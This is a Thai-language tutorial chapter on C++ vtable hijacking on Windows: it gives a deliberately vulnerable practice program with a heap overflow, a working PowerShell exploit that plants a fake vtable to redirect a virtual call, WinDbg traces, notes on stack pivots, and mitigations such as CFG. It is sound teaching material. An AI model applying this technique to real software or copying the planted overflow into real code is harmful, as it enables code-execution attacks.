---
title: vtable Hijacking
order: 20
draft: true
description: Heap Overflow ไปทับ vptr ของ object ข้าง ๆ แล้วชี้มันไปที่ vtable ปลอมของเรา
cover: /images/pwnbook/windows/cpp-objects/vtable-hijacking/cover.png
downloads:
  - name: win-vtable-hijacking.zip
    url: /downloads/pwnbook/windows/win-vtable-hijacking.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

# บทนำ

บทที่แล้วเราเห็นแล้วว่า object ของ C++ มี `vptr` อยู่ที่ 8 byte แรก และ มันอยู่บน Heap ซึ่งเขียนได้

บทนี้เราจะเอาบัค [Heap Overflow](/pwnbook/windows/heap-based/heap-overflow/) ตัวเดิมมาใช้ครับ แต่เปลี่ยนของที่อยู่ข้าง ๆ จาก struct ที่มี function pointer เป็น **object ของ C++**

> 🤔 "ก็แค่เขียน address ของ `win` ทับ `vptr` เหมือนบทก่อนไม่ได้เหรอ ?"

ไม่ได้ครับ และ นั่นแหละคือสิ่งที่ทำให้ `vtable` ต่างจาก function pointer ธรรมดา เดี๋ยวลองให้ดู

----
# โจทย์

```cpp title="vt.cpp" {7,41,43,44,48,49}
// vt.cpp
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>

char motd[0x40];                        // message of the day (ตัวแปร global)

class Pet {
public:
    virtual void speak() { puts("..."); }
    virtual void info()  { printf("note: %s\n", note); }
    char note[0x400];
};

class Dog : public Pet {
public:
    void speak() { puts("woof!"); }
};

void win() {
    puts("you win!");
    WinExec("calc.exe", SW_SHOW);
    ExitProcess(0);
}

int main(int argc, char **argv) {
    FILE *f;
    char *data, *name;
    size_t size;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2 || !(f = fopen(argv[1], "rb"))) {
        puts("usage: vt.exe <file>");
        return 1;
    }
    data = (char *)malloc(0x1000);
    size = fread(data, 1, 0x1000, f);
    if (size < sizeof(motd)) return 1;

    memcpy(motd, data, sizeof(motd));   // [1] 0x40 byte แรกของไฟล์ เก็บไว้ใน global

    name = (char *)malloc(0x400);       // [2] chunk ของเรา
    Pet *pet = new Dog();               // [3] object ที่มี vtable
    strcpy(pet->note, "good boy");
    printf("motd = %p\nname = %p\npet  = %p\n", motd, name, pet);

    memcpy(name, data + sizeof(motd), size - sizeof(motd));   // [4] Heap Overflow
    pet->speak();                       // [5] virtual call

    delete pet;
    free(name);
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl /GS- /Od /Zi vt.cpp /Fe:vt.exe /link /DYNAMICBASE:NO /FIXED /DEBUG
```

หน้าตาคล้ายโจทย์ `hof.c` มากครับ ที่ต่างคือ

- `[1]` 0x40 byte แรกของไฟล์ถูก copy ไปเก็บในตัวแปร global ชื่อ `motd` (เดี๋ยวจะรู้ว่าเอาไว้ทำอะไร)
- `[3]` ของที่อยู่ถัดจาก `name` คือ object `Dog` ที่สร้างด้วย `new`
- `[5]` โปรแกรมเรียก `pet->speak()` ซึ่งเป็น **virtual call**

```text title="PowerShell"
PS C:\pwn> .\vt.exe vt_ok.bin
motd = 0000000140075CD0
name = 000000000043F600
pet  = 000000000043FA10
woof!
```

`0x43FA10 - 0x43F600 = 0x410` ระยะเท่ากับบท Heap Overflow เป๊ะเลยครับ (`0x400` ของ `name` + header `0x10`) เพราะ `new` ของ C++ ข้างในก็เรียก `malloc` นั่นแหละ

```stack title="Heap"
* name | ข้อมูลของเรา (0x400 byte) | `memcpy` เขียนจากตรงนี้
! name + 0x400 | header ของ chunk ถัดไป (0x10 byte) |
! pet = name + 0x410 | vptr → vtable ของ Dog | เป้าหมาย
pet + 0x8 | note[0x400] |
```

# ลองทับตรง ๆ

ลองทำแบบที่เคยทำก่อนครับ `A` 0x400 ตัว `B` 16 ตัว แล้วตามด้วย `0x4141414141414141` ให้ทับ `vptr`

```text title="WinDbg" {5,7}
0:000> g
motd = 0000000140075CD0
name = 00000000004FF680
pet  = 00000000004FFA90
(fd0.11e8): Access violation - code c0000005 (first chance)
vt!main+0x187:
00000001`400011c7 ff10            call    qword ptr [rax] ds:41414141`41414141=????????????????
0:000> r rax, rcx, rip
rax=4141414141414141 rcx=00000000004ffa90 rip=00000001400011c7
```

พังครับ แต่ดูดี ๆ ว่าพังตรงไหน `rip` ยังอยู่ใน `main` อยู่เลย มัน **ยังไม่ได้กระโดดไปไหน**

โปรแกรมพังตอนพยายาม **อ่าน** memory ที่ `0x4141414141414141` เพื่อหาว่า function อยู่ที่ไหน ค่าที่เราเขียนไม่ได้กลายเป็น `rip` แต่กลายเป็น `rax` ซึ่งคือ **address ของตาราง**

เพราะฉะนั้นแล้วถ้าเราเขียน address ของ `win` ลงไปตรง ๆ โปรแกรมจะไปอ่าน 8 byte แรก **ของโค้ด `win`** แล้วกระโดดไปที่ค่านั้น ซึ่งไม่ใช่สิ่งที่เราต้องการเลยครับ

```flow title="สิ่งที่เราต้องมี"
vptr | เขียนทับด้วย address X | X คือที่ที่เราคุมข้อมูลได้ และ รู้ address
X | ข้างในต้องมี address ของ `win` | นี่คือ vtable ปลอม
+ win | `call [rax]` อ่านช่องที่ 0 ของ X แล้วกระโดดไป |
```

# หาที่วาง vtable ปลอม

เราต้องการ memory ที่มีคุณสมบัติ 2 ข้อครับ

1. เราเขียนข้อมูลลงไปได้
2. เรา **รู้ address ของมันก่อน** ที่จะส่ง payload

`name` บน Heap ผ่านข้อแรก แต่ไม่ผ่านข้อสอง address ของมันเปลี่ยนทุกครั้งที่รัน (`0x43F600`, `0x4FF680`, ...)

แต่โปรแกรมนี้มี `motd` ครับ เป็นตัวแปร global อยู่ใน section `.data` ของ `.exe` และ เพราะเรา compile แบบปิด `ASLR` มันเลยอยู่ที่ `0x140075CD0` ทุกครั้ง แถมโปรแกรมยัง copy 0x40 byte แรกของไฟล์เราลงไปให้ด้วย

```text title="WinDbg"
0:000> x vt!motd
00000001`40075cd0 vt!motd = char [64] ""
0:000> x vt!win
00000001`40001000 vt!win (void)
```

> [!NOTE]
> ในโลกจริงขั้นนี้คือส่วนที่ยากที่สุดครับ ถ้าเปิด `ASLR` เราต้องมี Information Leak ก่อน (เช่นบท [Heap Leak](/pwnbook/windows/heap-based/heap-leak/)) ไม่ว่าจะ leak address ของ Heap เพื่อวาง `vtable` ปลอมไว้ใน chunk ของเราเอง หรือ leak base ของ module เพื่อใช้ตัวแปร global แบบในโจทย์นี้

# Exploit

```memory
id: vt-hijack
title: Heap และ motd
caption: ก่อน `memcpy` ตัวที่ 2 : `vptr` ของ `pet` ยังชี้ไปที่ `vtable` ตัวจริงของ `Dog`
[motd (0x140075cd0)]
motd+0 | 0 |
motd+8 | 0 |
[Heap]
name | (ว่าง) | 0x400 byte
header | _HEAP_ENTRY | ของ chunk pet
vptr | 0x140062450 | Dog::`vftable'
note | "good boy" |
--- `[1]` โปรแกรม copy 0x40 byte แรกของไฟล์ลง `motd` เราใส่ address ของ `win` ไว้ทั้ง 2 ช่อง ตอนนี้ `motd` คือ `vtable` ปลอม
motd+0 = 0x140001000 | win #gold
motd+8 = 0x140001000 | win #gold
--- `[4]` `memcpy` ลง `name` เกินขนาด `A` เต็ม chunk แล้ว `B` ทับ header
name = AAAAAAAA... #dim
header = BBBBBBBBBBBBBBBB | พัง #red
--- 8 byte ถัดมาทับ `vptr` ด้วย address ของ `motd`
vptr = 0x140075cd0 | ชี้ไปที่ motd #red
--- `[5]` `pet->speak()` : อ่าน `vptr` ได้ `motd` อ่านช่องที่ 0 ได้ `win` แล้ว `call`
motd+0 #green
```

```powershell title="exploit.ps1"
function p64([Int64]$v) { [BitConverter]::GetBytes($v) }

$win  = 0x140001000                     # vt!win
$motd = 0x140075cd0                     # vt!motd

# [1] 0x40 byte แรก -> motd : vtable ปลอมของเรา
$payload  = p64 $win                    # ช่องที่ 0 : speak
$payload += p64 $win                    # ช่องที่ 1 : info
$payload += [byte[]](,0x00 * 0x30)

# [2] ที่เหลือ -> name : overflow ไปทับ vptr ของ pet
$payload += [byte[]](,0x41 * 0x400)     # name เต็ม chunk
$payload += [byte[]](,0x42 * 0x10)      # header ของ chunk ถัดไป
$payload += p64 $motd                   # vptr = motd

[IO.File]::WriteAllBytes("C:\pwn\vt.bin", [byte[]]$payload)
C:\pwn\vt.exe C:\pwn\vt.bin
```

```payload title="vt.bin"
mark: 0x40 = จบ motd
mark: 0x440 = จบ chunk name
mark: 0x450 = vptr
p64(0x140001000) | `motd+0` : ช่องที่ 0 ของ vtable ปลอม = `win` #gold
p64(0x140001000) | `motd+8` : ช่องที่ 1 #gold
"\x00" * 0x30 | ที่เหลือของ `motd` #dim
"A" * 0x400 | เต็ม chunk `name` #dim
"B" * 0x10 | header ของ `pet` (พัง) #gold
p64(0x140075cd0) | `vptr` = `motd` #red
```

เช็คใน `WinDbg` ก่อนครับ ว่า `motd` เป็น `vtable` ปลอมอย่างที่ตั้งใจ และ เราไปถึง `win` จากบรรทัดไหน

```text title="WinDbg" {2,3,7,8}
0:000> dps vt!motd L2
00000001`40075cd0  00000001`40001000 vt!win
00000001`40075cd8  00000001`40001000 vt!win
0:000> bp vt!win
0:000> g
Breakpoint 1 hit
vt!win:
0:000> k 3
Child-SP          RetAddr           Call Site
00000000`0014fe78 00000001`400011c9 vt!win
00000000`0014fe80 00000001`400015f8 vt!main+0x189
```

`win` ถูกเรียกจาก `main+0x189` ซึ่งก็คือบรรทัดถัดจาก `call qword ptr [rax]` ที่ `main+0x187` ตัวเดิมที่เคยพังเมื่อกี้ครับ

![calc](/images/pwnbook/windows/cpp-objects/vtable-hijacking/vt-calc.png "`you win!` และ `calc.exe`")

`you win!` และ `calc.exe` เด้งขึ้นมาครับ ^^ ผมรันซ้ำ 10 รอบได้ทั้ง 10 รอบ

> [!NOTE]
> ตอนลองรันไฟล์ปกติซ้ำ ๆ มีอยู่รอบหนึ่ง (รอบแรกหลัง compile) ที่ `pet` ไม่ได้อยู่ถัดจาก `name` ครับ ห่างไป `0x3f10` แทนที่จะเป็น `0x410` รอบอื่น ๆ ติดกันหมด เพราะฉะนั้นแล้วอย่าลืมว่าระยะบน Heap ไม่ได้การันตีเสมอไป เหมือนที่คุยกันในบท [Segment Heap และ Fragmentation](/pwnbook/windows/heap-based/segment-heap-and-fragmentation/)

# rcx ยังเป็นของเรา

มีของแถมอีกอย่างที่ function pointer ธรรมดาไม่มีครับ ดู register ตอนพังอีกที

```text
rax=4141414141414141 rcx=00000000004ffa90
```

`rcx` คือ `this` ซึ่งก็คือ address ของ `pet` และ ข้อมูลใน `pet` ถัดจาก `vptr` ไป (`note`) **เราเขียนทับได้หมด** ด้วย overflow ตัวเดียวกัน

แปลว่าตอนที่เราคุม `rip` ได้ argument ตัวแรกของ function ปลายทางคือ **pointer ไปหาข้อมูลของเรา** เสมอ ในโจทย์นี้ `win` ไม่ได้รับ argument เลยไม่ได้ใช้ แต่ใน exploit จริงนี่คือจุดเริ่มต้นของท่าต่อไป เช่น

| ปลายทาง | ใช้ `rcx` ยังไง |
|:---|:---|
| gadget แบบ `xchg rax, rsp ; ret` หรือ `mov rsp, [rcx+N] ; ret` | ย้าย stack มาที่ข้อมูลของเรา แล้วต่อด้วย `ROP` (`Stack Pivot` แบบเดียวกับที่ทำในฝั่ง Kernel) |
| function อื่นในโปรแกรมที่รับ object เป็น argument | ให้มันทำงานกับ object ปลอมของเรา (บทถัดไป) |

> [!NOTE]
> ผมไม่ได้ทำ `Stack Pivot` ในบทนี้นะครับ ตารางนี้เล่าให้เห็นว่าทำไม `rcx` ถึงสำคัญเฉย ๆ

# ในโลกจริง

บัคที่ใช้เขียนทับ `vptr` ไม่จำเป็นต้องเป็น Heap Overflow ครับ จริง ๆ แล้วท่าที่เจอบ่อยกว่าใน browser คือ

| บัค | ได้ `vptr` มายังไง |
|:---|:---|
| [Heap Overflow](/pwnbook/windows/heap-based/heap-overflow/) | เขียนเลยจาก chunk ข้าง ๆ (บทนี้) |
| [Use After Free](/pwnbook/windows/heap-based/use-after-free/) | object ถูก `delete` ไปแล้ว เราขอ memory ขนาดเท่ากันมาทับ ข้อมูลของเราเลยอยู่ตรง `vptr` พอดี โดยไม่ต้องยุ่งกับ header เลย |
| [Type Confusion](/pwnbook/windows/heap-based/type-confusion/) | โปรแกรมมอง object ของ class หนึ่งเป็นอีก class หนึ่ง ข้อมูลธรรมดาเลยถูกอ่านเป็น `vptr` |

# วิธีป้องกัน

- แก้ที่บัค: เช็คขนาดก่อน `memcpy`
- ฝั่ง compiler: **`CFG`** (`/guard:cf`) จะเช็คปลายทางของ virtual call ทุกตัวก่อนกระโดด ซึ่งเราจะเอาโจทย์นี้ไปลองกับมันในบทถัดไปครับ

# สรุป

- เขียนทับ `vptr` ด้วย address ของ `win` ตรง ๆ ไม่ได้ เพราะ virtual call dereference 2 ชั้น
- ต้องมี `vtable` ปลอมใน memory ที่ **เรารู้ address** แล้วชี้ `vptr` ไปที่นั่น
- ตอนที่คุม `rip` ได้ `rcx` ชี้ไปที่ object ซึ่งเราคุมข้อมูลได้ด้วย
- `Use After Free` และ `Type Confusion` ก็จบที่ `vptr` เหมือนกัน

ประมาณนี้ครับ!
